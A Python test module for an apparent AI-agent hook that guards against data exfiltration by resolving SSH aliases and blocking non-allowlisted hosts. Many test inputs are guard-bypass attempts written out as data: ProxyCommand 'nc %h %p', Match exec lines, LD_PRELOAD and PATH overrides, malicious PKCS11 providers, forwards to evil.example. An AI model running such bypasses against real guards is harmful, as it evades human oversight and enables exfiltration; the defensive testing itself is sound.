#!/usr/bin/env python3
"""Regression tests for SSH config-alias resolution in the exfiltration guard.

The guard resolves an ssh/scp/sftp/rsync destination through ``ssh -G`` before
matching the host allowlist, so a config alias for an allowlisted lab host is
permitted while every uncertainty fails closed. These cases cover that resolver
(``_SshResolver`` in ``exfil_bash_network.py``) and the dispatcher/lexer state
it depends on.

They live in their own module, built on the shared :class:`GuardFixture`
imported from ``test_exfiltration_guard_check.py`` (imported, not duplicated, so
every module exercises the same scratch-repository fixture). CI runs every
``test_exfiltration_guard_*.py`` module via
``python3 -m unittest discover -p "test_exfiltration_guard_*.py"``.

The resolution path is driven deterministically without a real SSH config: the
fixture installs a fake, trusted ``ssh`` (and, for scp/sftp, a fake client whose
compiled-in helper is that ssh) and points the resolver's config roots at an
isolated tree, through the module-level seams the resolver reads
(``exfil_bash_network.SYSTEM_PREFIXES`` / ``_passwd_home`` /
``_system_ssh_config_path``). The fake ``ssh`` records every invocation, so a
test can prove the guard did *not* run ``ssh -G`` on a config it blocked.

Run from the repo root:

    python3 -m pytest .claude/hooks/lib/test_exfiltration_guard_ssh_alias.py -q
"""
import json
import os
import stat

import exfil_bash_lex as lex
import exfil_bash_network as net

from test_exfiltration_guard_check import GuardFixture


# A fake ``ssh`` that emits deterministic ``-G`` output. It records that it ran
# (so a test can prove the guard blocked before resolution), records the ``-F``
# value it was handed (so a test can prove resolution reads the isolated
# snapshot, not the live config), honours an ``-o HostName=`` override exactly as
# the forwarding contract requires the guard to forward it, and otherwise looks
# the destination up in a baked-in mapping (default: the host resolves to itself).
_FAKE_SSH = r'''#!/usr/bin/env python3
import json, os, sys
RAN = __RAN__
FVAL = __FVAL__
MAPPING = json.loads(__MAPPING__)
VALUE_FLAGS = {"-F", "-l", "-o", "-i", "-p", "-c", "-b", "-m", "-R", "-L", "-D",
               "-w", "-W", "-Q", "-S", "-E", "-B", "-I", "-P", "-J"}
with open(RAN, "a") as fh:
    fh.write("x")
args = sys.argv[1:]
dest = None
override_host = None
f_value = None
i = 0
while i < len(args):
    a = args[i]
    if a == "-G":
        i += 1
        continue
    if a == "-F":
        f_value = args[i + 1] if i + 1 < len(args) else None
        i += 2
        continue
    if a == "-o" and i + 1 < len(args):
        if args[i + 1].lower().startswith("hostname="):
            override_host = args[i + 1].split("=", 1)[1]
        i += 2
        continue
    if a.startswith("-o") and len(a) > 2:
        if a[2:].lower().startswith("hostname="):
            override_host = a[2:].split("=", 1)[1]
        i += 1
        continue
    if a in VALUE_FLAGS:
        i += 2
        continue
    if a.startswith("-"):
        i += 1
        continue
    dest = a
    break
if f_value is not None:
    with open(FVAL, "w") as fh:
        fh.write(f_value)
entry = MAPPING.get(dest, {})
if entry.get("fail"):
    sys.exit(1)
if entry.get("malformed") == "missing":
    print("proxyjump none")
    sys.exit(0)
if entry.get("malformed") == "dup":
    print("hostname a")
    print("hostname b")
    sys.exit(0)
if entry.get("malformed") == "empty":
    print("hostname a")
    print("proxycommand")
    sys.exit(0)
host = override_host or entry.get("hostname")
if host is None:
    bare = dest or ""
    if "@" in bare:
        bare = bare.split("@", 1)[1]
    host = bare.split(":", 1)[0]
print("hostname " + host)
print("proxyjump " + entry.get("proxyjump", "none"))
print("proxycommand " + entry.get("proxycommand", "none"))
'''


class SshAliasFixture(GuardFixture):
    """A scratch repo plus a fake trusted ssh/scp/sftp and an isolated config
    tree, wired through the resolver's module-level seams."""

    def setUp(self):
        super().setUp()
        self.home = os.path.join(self.root, "home")
        os.makedirs(os.path.join(self.home, ".ssh"))
        self.bindir = os.path.join(self.root, "bin")
        os.makedirs(self.bindir)
        self.sysconf = os.path.join(self.root, "sys_ssh_config")
        self._write(os.path.relpath(self.sysconf, self.root), "")
        self.ran = os.path.join(self.root, "ssh_ran")
        self.fval = os.path.join(self.root, "ssh_fval")
        self.mapping = {}
        self._install_fake_ssh()
        self._orig_path = os.environ.get("PATH", "")
        os.environ["PATH"] = self.bindir + os.pathsep + self._orig_path
        self.addCleanup(os.environ.__setitem__, "PATH", self._orig_path)
        self._patch("SYSTEM_PREFIXES", (self.bindir + os.sep,) + net.SYSTEM_PREFIXES)
        self._patch("_passwd_home", lambda: self.home)
        self._patch("_system_ssh_config_path", lambda binary: self.sysconf)

    def _patch(self, name, value):
        original = getattr(net, name)
        setattr(net, name, value)
        self.addCleanup(setattr, net, name, original)

    def _install_fake_ssh(self):
        script = (_FAKE_SSH
                  .replace("__RAN__", repr(self.ran))
                  .replace("__FVAL__", repr(self.fval))
                  .replace("__MAPPING__", repr(json.dumps(self.mapping))))
        path = os.path.join(self.bindir, "ssh")
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(script)
        os.chmod(path, os.stat(path).st_mode | stat.S_IEXEC | stat.S_IXGRP | stat.S_IXOTH)

    def _install_fake_client(self, name, helper="ssh"):
        """A fake scp/sftp whose only embedded ``/ssh`` path is the sibling ssh."""
        helper_path = os.path.join(self.bindir, helper)
        path = os.path.join(self.bindir, name)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write("#!/bin/sh\n# compiled-in ssh helper: " + helper_path + "\nexit 0\n")
        os.chmod(path, os.stat(path).st_mode | stat.S_IEXEC | stat.S_IXGRP | stat.S_IXOTH)

    def set_map(self, mapping):
        self.mapping = mapping
        self._install_fake_ssh()

    def user_config(self, text):
        with open(os.path.join(self.home, ".ssh", "config"), "w", encoding="utf-8") as handle:
            handle.write(text)

    def absent_system_config(self):
        self._patch("_system_ssh_config_path", lambda binary: os.path.join(self.root, "nope"))

    def ssh_ran(self):
        return os.path.exists(self.ran)


class AliasResolutionTests(SshAliasFixture):
    """The originally reported case and its fail-closed mirror."""

    def test_alias_to_allowlisted_host_is_allowed(self):
        """`ssh amd-halo-ci`, whose config maps HostName to the allowlisted
        `amd-halo`, resolves and is allowed — the reported case."""
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}})
        self.user_config("Host amd-halo-ci\n  HostName amd-halo\n")
        self.assertAllowed(self.bash("ssh amd-halo-ci"))
        self.assertTrue(self.ssh_ran())

    def test_alias_to_non_allowlisted_host_blocks(self):
        self.set_map({"evil-alias": {"hostname": "evil.example"}})
        self.user_config("Host evil-alias\n  HostName evil.example\n")
        self.assertBlocked(self.bash("ssh evil-alias"), "not an allowlisted")

    def test_bare_allowlisted_literal_still_allowed(self):
        self.assertAllowed(self.bash("ssh amd-halo"))

    def test_proxyjump_to_non_allowlisted_blocks(self):
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo", "proxyjump": "evil-jump"},
                      "evil-jump": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("ssh amd-halo-ci"), "not an allowlisted")

    def test_proxycommand_alias_blocks(self):
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo", "proxycommand": "nc %h %p"}})
        self.assertBlocked(self.bash("ssh amd-halo-ci"), "ProxyCommand")


class OverrideAndUserTests(SshAliasFixture):
    """Host/config-selecting overrides are forwarded to ssh -G, and the login
    user is preserved."""

    def test_o_hostname_override_blocks_both_spellings(self):
        for cmd in ("ssh -o HostName=evil.example amd-halo",
                    "ssh -oHostName=evil.example amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "not an allowlisted")

    def test_user_preserved_for_match_user_route(self):
        self.set_map({"attacker@amd-halo-ci": {"hostname": "evil.example"},
                      "amd-halo-ci": {"hostname": "amd-halo"}})
        self.assertBlocked(self.bash("ssh attacker@amd-halo-ci"), "not an allowlisted")
        self.assertAllowed(self.bash("ssh amd-halo-ci"))

    def test_user_preserved_for_scp_remote_spec(self):
        self._install_fake_client("scp")
        self.set_map({"attacker@amd-halo-ci": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("scp f attacker@amd-halo-ci:/x"), "not an allowlisted")

    def test_uri_destination_keeps_user(self):
        self._install_fake_client("sftp")
        self.set_map({"attacker@amd-halo-ci": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("sftp sftp://attacker@amd-halo-ci/"), "not an allowlisted")


class RejectedOptionTests(SshAliasFixture):
    """Command-line options refused before resolution."""

    def test_command_executing_o_forms_rejected(self):
        for value in ("ProxyCommand=nc", "ProxyJump=evil", "LocalCommand=x",
                      "PermitLocalCommand=yes", "KnownHostsCommand=/tmp/x",
                      "proxycommand=nc"):
            for cmd in (f"ssh -o {value} amd-halo", f"ssh -o{value} amd-halo"):
                with self.subTest(cmd=cmd):
                    self.assertBlocked(self.bash(cmd))
                    self.assertFalse(self.ssh_ran())

    def test_canonicalization_refused_on_command_line(self):
        cmd = "ssh -o CanonicalizeHostname=yes -o CanonicalDomains=evil.example amd-halo-ci"
        self.assertBlocked(self.bash(cmd))
        self.assertFalse(self.ssh_ran())

    def test_provider_options_refused(self):
        for value in ("PKCS11Provider=/tmp/evil.so", "SecurityKeyProvider=/tmp/evil.so"):
            with self.subTest(value=value):
                self.assertBlocked(self.bash(f"ssh -o {value} amd-halo-ci"))
                self.assertFalse(self.ssh_ran())

    def test_include_o_refused(self):
        for cmd in ("ssh -o Include=/tmp/x amd-halo", "ssh -oInclude=/tmp/x amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())

    def test_forwarding_and_control_refused(self):
        for cmd in ("ssh -W evil.example:443 amd-halo-ci",
                    "ssh -L 8080:evil.example:443 amd-halo-ci",
                    "ssh -o LocalForward=8080:evil.example:443 amd-halo-ci",
                    "ssh -S /tmp/sock amd-halo-ci"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())


class EnvironmentOverrideTests(SshAliasFixture):
    """A binary/library/config-selecting environment override blocks."""

    def test_leading_overrides_block(self):
        for cmd in ("HOME=/tmp/evil ssh amd-halo", "PATH=/tmp ssh amd-halo",
                    "LD_PRELOAD=/tmp/x.so ssh amd-halo", "SSH_ASKPASS=/tmp/x ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())

    def test_harmless_leading_assignment_allowed(self):
        self.assertAllowed(self.bash("LANG=C ssh amd-halo"))

    def test_preceding_overrides_block(self):
        for cmd in ("export HOME=/tmp/evil; ssh amd-halo", "PATH=/tmp; ssh amd-halo",
                    "HOME=/tmp/evil; ssh amd-halo", "unset PATH; ssh amd-halo",
                    "declare PATH=/tmp; ssh amd-halo", "readonly HOME=/x; ssh amd-halo",
                    "source env.sh; ssh amd-halo", ". env.sh; ssh amd-halo",
                    "eval 'PATH=/tmp'; ssh amd-halo-ci"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))

    def test_env_wrapper_forms_block(self):
        for cmd in ("env -i ssh amd-halo", "env -u PATH ssh amd-halo",
                    "env -u HOME ssh amd-halo", "env -u LD_PRELOAD ssh amd-halo",
                    "env -u SSH_ASKPASS ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))

    def test_unrelated_preceding_assignment_allowed(self):
        self.assertAllowed(self.bash("export PATH=$PATH:/x; ls"))
        self.assertAllowed(self.bash("export EDITOR=vim; ssh amd-halo"))


class TrustedBinaryTests(SshAliasFixture):
    """Owner decision 2: an untrusted or redirected family executable blocks;
    owner decision 8: a uid-changing wrapper blocks."""

    def test_path_qualified_ssh_blocks(self):
        self.assertBlocked(self.bash("/tmp/ssh amd-halo-ci"))
        self.assertFalse(self.ssh_ran())

    def test_hash_redefinition_blocks(self):
        self.assertBlocked(self.bash("hash -p /tmp/ssh ssh; ssh amd-halo-ci"))
        self.assertBlocked(self.bash("hash -r; ssh amd-halo-ci"))

    def test_uid_changing_wrapper_blocks(self):
        for cmd in ("sudo -u root ssh amd-halo-ci", "doas ssh amd-halo-ci",
                    "sudo ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())

    def test_untrusted_path_ssh_blocks(self):
        # A fake ssh first on PATH but outside the trusted prefixes.
        self._patch("SYSTEM_PREFIXES", tuple(p for p in net.SYSTEM_PREFIXES
                                             if not p.startswith(self.bindir)))
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())


class ConfigScanTests(SshAliasFixture):
    """The static config scan: a command-executing directive, or any content
    uncertainty, blocks before ssh -G; only a genuinely absent chain falls back."""

    def test_match_exec_blocks_without_running_ssh_g(self):
        self.user_config('Host amd-halo-ci\n  HostName amd-halo\nMatch exec "touch /tmp/pwn"\n')
        self.assertBlocked(self.bash("ssh amd-halo-ci"))
        self.assertFalse(self.ssh_ran())

    def test_match_exec_blocks_even_for_allowlisted_literal(self):
        self.user_config('Match exec "touch /tmp/pwn"\n')
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_whole_file_unrelated_directive_blocks(self):
        """Owner decision 1: a ProxyCommand for an unrelated host blocks every
        ssh-family command on the node."""
        self.user_config("Host other\n  ProxyCommand nc %h %p\n")
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_unparseable_config_blocks(self):
        with open(os.path.join(self.home, ".ssh", "config"), "wb") as handle:
            handle.write(b"\xff\xfe not valid utf-8 \x80\x81\n")
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_token_include_blocks(self):
        self.user_config("Include %d/.ssh/extra\n")
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_canonicalization_in_config_blocks(self):
        self.user_config("Host *\n  CanonicalizeHostname yes\n  CanonicalDomains evil.example\n")
        self.assertBlocked(self.bash("ssh amd-halo-ci"))
        self.assertFalse(self.ssh_ran())

    def test_provider_in_config_blocks(self):
        self.user_config("Host *\n  PKCS11Provider /tmp/evil.so\n")
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_snapshot_is_isolated_not_live_config(self):
        """Owner decision 6: ssh -G reads an isolated snapshot, not the live
        config file."""
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}})
        self.user_config("Host amd-halo-ci\n  HostName amd-halo\n")
        self.assertAllowed(self.bash("ssh amd-halo-ci"))
        with open(self.fval, encoding="utf-8") as handle:
            used = handle.read()
        self.assertNotEqual(used, os.path.join(self.home, ".ssh", "config"))


class ToctouPoisonTests(SshAliasFixture):
    """A write into the config chain earlier on the line, or an unproven earlier
    command, poisons the scan (owner decision 3)."""

    def test_redirect_into_chain_blocks(self):
        self.assertBlocked(self.bash("printf 'ProxyCommand x\\n' > ~/.ssh/config; ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_in_place_mutator_blocks(self):
        self.assertBlocked(self.bash("sed -i s/a/b/ ~/.ssh/config; ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_own_redirect_into_chain_blocks(self):
        self.assertBlocked(self.bash("ssh amd-halo-ci > ~/.ssh/config"))

    def test_read_only_preceding_command_allowed(self):
        self.assertAllowed(self.bash("cat /etc/hostname; ssh amd-halo"))

    def test_write_outside_chain_allowed(self):
        self.assertAllowed(self.bash("echo x > /tmp/unrelated_guard_test; ssh amd-halo"))


class ResolutionFailureTests(SshAliasFixture):
    """ssh -G failure: literal fallback only for a bare destination with an
    absent chain; otherwise block."""

    def test_bare_failure_with_absent_chain_falls_back(self):
        self.absent_system_config()
        self.set_map({"amd-halo": {"fail": True}, "evil.example": {"fail": True}})
        self.assertAllowed(self.bash("ssh amd-halo"))
        self.assertBlocked(self.bash("ssh evil.example"), "not an allowlisted")

    def test_failure_with_override_blocks(self):
        self.absent_system_config()
        self.set_map({"amd-halo": {"fail": True}})
        self.assertBlocked(self.bash("ssh -o HostName=amd-halo amd-halo"))

    def test_failure_with_reachable_config_blocks(self):
        self.user_config("Host amd-halo\n  HostName amd-halo\n")
        self.set_map({"amd-halo": {"fail": True}})
        self.assertBlocked(self.bash("ssh amd-halo"))

    def test_malformed_output_blocks(self):
        self.absent_system_config()
        self.set_map({"amd-halo": {"malformed": "missing"}})
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.set_map({"amd-halo": {"malformed": "dup"}})
        self.assertBlocked(self.bash("ssh amd-halo"))

    def test_recognized_key_with_no_value_blocks(self):
        # A zero-exit answer carrying a recognized key with no value (e.g. a
        # bare `proxycommand` line) is malformed, not a clean `none`, and the
        # strict schema must fail closed rather than accept it as resolved.
        self.absent_system_config()
        self.set_map({"amd-halo": {"malformed": "empty"}})
        self.assertBlocked(self.bash("ssh amd-halo"))


class JumpHostTests(SshAliasFixture):
    """-J jump-host aliases resolve before the allowlist match, and a hop does
    not inherit the target's options."""

    def test_jump_alias_resolves(self):
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}, "amd-halo": {"hostname": "amd-halo"}})
        self.assertAllowed(self.bash("ssh -J amd-halo-ci amd-halo"))
        self.set_map({"evil-alias": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("ssh -J evil-alias amd-halo"), "not an allowlisted")

    def test_hop_does_not_inherit_target_hostname(self):
        # The target is overridden to the allowlisted amd-halo, but the jump
        # resolves on its own name to a non-allowlisted host.
        self.set_map({"evil-jump": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("ssh -o HostName=amd-halo -J evil-jump amd-halo"),
                           "not an allowlisted")

    def test_remote_region_jump_still_literal_checked(self):
        self.set_map({"evil-host": {"hostname": "evil.example"}})
        self.assertBlocked(self.bash("ssh evil-host true -J amd-halo"))


class ScpSftpRsyncTests(SshAliasFixture):
    """Per-program behaviour for scp, sftp and rsync destinations."""

    def test_scp_alias_resolves(self):
        self._install_fake_client("scp")
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}})
        self.assertAllowed(self.bash("scp f amd-halo-ci:/x"))

    def test_two_destinations_sharing_a_jump_not_a_cycle(self):
        # Cycle detection is scoped to each top-level destination. Two scp
        # destinations that route through the same configured jump are not a
        # cycle, so the shared hop must not be reported as one for the second.
        self._install_fake_client("scp")
        self.set_map({"h1": {"hostname": "amd-halo", "proxyjump": "commonjump"},
                      "h2": {"hostname": "amd-halo", "proxyjump": "commonjump"},
                      "commonjump": {"hostname": "amd-halo"}})
        self.assertAllowed(self.bash("scp f h1:/x h2:/y"))

    def test_scp_option_after_operand_blocks(self):
        self._install_fake_client("scp")
        self.assertBlocked(self.bash("scp f amd-halo-ci:/x -o HostName=amd-halo"), "ambiguous")

    def test_sftp_bypass_flags_refused(self):
        self._install_fake_client("sftp")
        for cmd in ("sftp -S /tmp/x amd-halo-ci", "sftp -D /tmp/x amd-halo-ci"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())

    def test_scp_untrusted_helper_blocks(self):
        # A fake scp whose only embedded /ssh path is not the sibling ssh.
        path = os.path.join(self.bindir, "scp")
        with open(path, "w", encoding="utf-8") as handle:
            handle.write("#!/bin/sh\n# helper: /nonexistent/elsewhere/ssh\nexit 0\n")
        os.chmod(path, 0o755)
        self.assertBlocked(self.bash("scp f amd-halo-ci:/x"))

    def test_rsync_daemon_destination_literal_matched(self):
        # rsync is absent in this sandbox, so resolution is skipped and the
        # literal daemon host is matched; amd-halo-ci is not allowlisted.
        self.assertBlocked(self.bash("rsync -av src amd-halo-ci::module"), "not an allowlisted")


# Captured at import, before any test patches it, so the derivation tests below
# can re-install the real ``_system_ssh_config_path`` and drive it with fake
# binaries rather than the fixture's general-path override.
_REAL_DERIVE = net._system_ssh_config_path


class SystemConfigDerivationTests(SshAliasFixture):
    """Owner decision 10: the system config path is confirmed against the
    ``_KNOWN_SSH_SYSCONF`` table derived statically from the resolving binary."""

    def setUp(self):
        super().setUp()
        self._patch("_system_ssh_config_path", _REAL_DERIVE)
        self.sysdir = os.path.join(self.root, "etcssh")
        os.makedirs(self.sysdir)
        self.table_path = os.path.join(self.sysdir, "ssh_config")

    def _embed_in_fake_ssh(self, paths):
        path = os.path.join(self.bindir, "ssh")
        with open(path, encoding="utf-8") as handle:
            script = handle.read()
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(script + "\n# embedded: " + " ".join(paths) + "\n")

    def test_table_match_scans_derived_path(self):
        with open(self.table_path, "w", encoding="utf-8") as handle:
            handle.write('Match exec "touch /tmp/x"\n')
        self._patch("_KNOWN_SSH_SYSCONF", {self.bindir + os.sep: self.table_path})
        self._embed_in_fake_ssh([self.table_path])
        self.assertBlocked(self.bash("ssh amd-halo-ci"))
        self.assertFalse(self.ssh_ran())

    def test_no_table_entry_blocks(self):
        self._patch("_KNOWN_SSH_SYSCONF", {})
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_embedded_path_differs_from_table_blocks(self):
        other = os.path.join(self.root, "otherdir", "ssh_config")
        os.makedirs(os.path.dirname(other))
        with open(other, "w", encoding="utf-8") as handle:
            handle.write("Host *\n")
        self._patch("_KNOWN_SSH_SYSCONF", {self.bindir + os.sep: self.table_path})
        self._embed_in_fake_ssh([other])
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())


class CommandParsingHardeningTests(SshAliasFixture):
    """Command forms whose parsing used to hide the ssh command, a forwarding
    flag or a config write from the resolver."""

    def test_redirection_only_write_poisons_chain(self):
        """A redirection-only command still writes its target, so a later ssh
        on the same line must not trust a scan of the chain it wrote."""
        for cmd in ("> ~/.ssh/config; ssh amd-halo",
                    ">> ~/.ssh/config; ssh amd-halo",
                    "cd /tmp > ~/.ssh/config; ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "SSH config chain")
                self.assertFalse(self.ssh_ran())

    def test_env_cluster_with_unset_operand(self):
        """`env -iu PATH` is `-i` plus `-u PATH`: the operand is consumed, the
        real program is ssh, and the env-override marker still refuses it."""
        for args in (["env", "-iu", "PATH", "ssh", "amd-halo"],
                     ["env", "-iuPATH", "ssh", "amd-halo"]):
            with self.subTest(args=args):
                real, _env, markers = lex.unwrap_with_env(args)
                self.assertEqual(["ssh", "amd-halo"], real)
                self.assertTrue(markers.env_override)
        for cmd in ("env -iu PATH ssh amd-halo", "env -iuPATH ssh amd-halo",
                    "env -0u HOME ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "env -i/-u")
                self.assertFalse(self.ssh_ran())

    def test_env_unset_of_harmless_name_is_not_an_override(self):
        real, _env, markers = lex.unwrap_with_env(["env", "-ui", "ssh", "amd-halo"])
        self.assertEqual(["ssh", "amd-halo"], real)
        self.assertFalse(markers.env_override)

    def test_uid_wrapper_long_and_clustered_options(self):
        """sudo's long options and a short cluster ending in a value option are
        parsed, so the real program stays visible and the uid marker refuses it."""
        for cmd in ("sudo --user root ssh amd-halo", "sudo --user=root ssh amd-halo",
                    "sudo --us root ssh amd-halo", "sudo -iu root ssh amd-halo",
                    "sudo -Hu root ssh amd-halo", "sudo --preserve-env -u root ssh amd-halo",
                    "sudo -- ssh amd-halo", "doas -a style ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "uid-changing")
                self.assertFalse(self.ssh_ran())

    def test_uid_wrapper_unrecognized_option_refused(self):
        for cmd in ("sudo --bogus root ssh amd-halo", "sudo -Z root ssh amd-halo",
                    "sudo --s root ssh amd-halo", "doas -x root ssh amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "cannot parse")
                self.assertFalse(self.ssh_ran())

    def test_sudo_no_update_long_option(self):
        """`--no-update` is the long spelling of sudo's `-N`: it takes no value,
        and `--no` is ambiguous with `--non-interactive`, as getopt_long reads it."""
        real, _env, markers = lex.unwrap_with_env(["sudo", "--no-update", "curl", "x"])
        self.assertEqual(["curl", "x"], real)
        self.assertTrue(markers.uid_wrapper)
        real, _env, _markers = lex.unwrap_with_env(["sudo", "--non", "curl", "x"])
        self.assertEqual(["curl", "x"], real)
        with self.assertRaises(lex.GuardError):
            lex.unwrap_with_env(["sudo", "--no", "curl", "x"])

    def test_env_optional_signal_options_do_not_consume_next_word(self):
        """GNU env's `--block-signal`, `--default-signal` and `--ignore-signal`
        take an optional value, which getopt_long reads only in the `=` form:
        `env --block-signal PIPE ssh` runs `PIPE`, so the next word is the program."""
        for opt in ("--block-signal", "--default-signal", "--ignore-signal"):
            with self.subTest(opt=opt):
                real, _env, _markers = lex.unwrap_with_env(["env", opt + "=PIPE", "ssh", "amd-halo"])
                self.assertEqual(["ssh", "amd-halo"], real)
                real, _env, _markers = lex.unwrap_with_env(["env", opt, "PIPE", "ssh", "amd-halo"])
                self.assertEqual(["PIPE", "ssh", "amd-halo"], real)

    def test_uid_wrapper_unwraps_to_real_program(self):
        real, _env, markers = lex.unwrap_with_env(["sudo", "--user", "root", "curl", "x"])
        self.assertEqual(["curl", "x"], real)
        self.assertTrue(markers.uid_wrapper)

    def test_control_master_flag_refused_in_every_spelling(self):
        for cmd in ("ssh -M amd-halo", "ssh -MM amd-halo", "ssh -vM amd-halo",
                    "ssh -Mv amd-halo", "ssh amd-halo -M", "ssh -4M amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd), "forwarding or control")
                self.assertFalse(self.ssh_ran())

    def test_clustered_value_flag_refused(self):
        """A value flag at the end of a cluster (`-vL`, `-vo`) is parsed the way
        ssh's getopt reads it, not as an unknown flag followed by a host."""
        for cmd in ("ssh -vL 8080:evil.example:443 amd-halo",
                    "ssh -vo ProxyCommand=nc amd-halo",
                    "ssh -vW evil.example:443 amd-halo"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.bash(cmd))
                self.assertFalse(self.ssh_ran())

    def test_clustered_harmless_flags_still_allowed(self):
        self.assertAllowed(self.bash("ssh -vp 22 amd-halo"))
        self.assertAllowed(self.bash("ssh -4v amd-halo uptime -M"))


class IncludeParsingTests(SshAliasFixture):
    """Include expansion and config tokenization match what OpenSSH reads."""

    def test_relative_include_in_system_config_resolves_under_its_directory(self):
        """OpenSSH resolves a relative Include in the system config against the
        system config directory, not ~/.ssh."""
        with open(self.sysconf, "w", encoding="utf-8") as handle:
            handle.write("Include extra_sys\n")
        self._write("extra_sys", "Host *\n  ProxyCommand nc %h %p\n")
        self.assertBlocked(self.bash("ssh amd-halo"), "ProxyCommand")
        self.assertFalse(self.ssh_ran())

    def test_nested_user_include_resolves_under_dot_ssh(self):
        """A relative Include inside a file the user config included is still
        resolved against ~/.ssh, as OpenSSH does for the whole user chain."""
        os.makedirs(os.path.join(self.home, ".ssh", "sub"))
        with open(os.path.join(self.home, ".ssh", "sub", "a"), "w", encoding="utf-8") as handle:
            handle.write("Include b\n")
        with open(os.path.join(self.home, ".ssh", "b"), "w", encoding="utf-8") as handle:
            handle.write('Match exec "touch /tmp/pwn"\n')
        self.user_config("Include sub/a\n")
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_double_quoted_include_with_spaces_is_scanned(self):
        spaced = os.path.join(self.root, "dir with spaces")
        os.makedirs(spaced)
        with open(os.path.join(spaced, "extra"), "w", encoding="utf-8") as handle:
            handle.write('Match exec "touch /tmp/pwn"\n')
        self.user_config(f'Include "{spaced}/extra"\n')
        self.assertBlocked(self.bash("ssh amd-halo"))
        self.assertFalse(self.ssh_ran())

    def test_include_form_scanner_cannot_reproduce_blocks(self):
        for text in ("Include '/tmp/a b'\n", "Include /tmp/a\\ b\n", 'Include "/tmp/open\n'):
            with self.subTest(text=text):
                self.user_config(text)
                self.assertBlocked(self.bash("ssh amd-halo"))
                self.assertFalse(self.ssh_ran())

    def test_quoted_or_negated_directive_keyword_still_dangerous(self):
        for text in ('"Match" "exec" "touch /tmp/pwn"\n', 'Match !exec "touch /tmp/pwn"\n',
                     'LocalCommand="touch /tmp/pwn"\n', 'Match exec="touch /tmp/pwn"\n',
                     'Ma"tch" exec "touch /tmp/pwn"\n', 'Proxy"Command" nc %h %p\n'):
            with self.subTest(text=text):
                self.user_config(text)
                self.assertBlocked(self.bash("ssh amd-halo"))
                self.assertFalse(self.ssh_ran())

    def test_leading_equals_before_keyword_still_dangerous(self):
        """OpenSSH's ``strdelim`` skips one ``=`` (and the whitespace after it)
        before the keyword, so ``= Match exec cmd`` is a Match exec line."""
        for text in ('= Match exec "touch /tmp/pwn"\n', '=Match exec "touch /tmp/pwn"\n',
                     '  =  "ProxyCommand" nc %h %p\n', '= LocalCommand touch /tmp/pwn\n'):
            with self.subTest(text=text):
                self.user_config(text)
                self.assertBlocked(self.bash("ssh amd-halo"))
                self.assertFalse(self.ssh_ran())

    def test_empty_quoted_keyword_blocks(self):
        """An empty quoted first token makes OpenSSH read the next word as the
        keyword, so ``"" Match exec cmd`` must not pass as an ignorable line."""
        for text in ('"" Match exec "touch /tmp/pwn"\n', '""ProxyCommand nc %h %p\n'):
            with self.subTest(text=text):
                self.user_config(text)
                self.assertBlocked(self.bash("ssh amd-halo"))
                self.assertFalse(self.ssh_ran())

    def test_quoted_keyword_followed_by_equals_blocks(self):
        """After a quoted keyword ``strdelim`` does not drop an ``=``, so
        ``"Include" = x`` makes OpenSSH include ``~/.ssh/=``, which the scan
        would not read; the form is refused."""
        for text in ('"Include" = /dev/null\n', '"Include"=extra\n'):
            with self.subTest(text=text):
                self.user_config(text)
                self.assertBlocked(self.bash("ssh amd-halo"), "followed by '='")
                self.assertFalse(self.ssh_ran())

    def test_double_leading_equals_line_is_ignored(self):
        """A second ``=`` leaves OpenSSH an empty keyword, so the line is ignored
        and does not block a clean alias."""
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}})
        self.user_config("== Match exec x\nHost amd-halo-ci\n  HostName amd-halo\n")
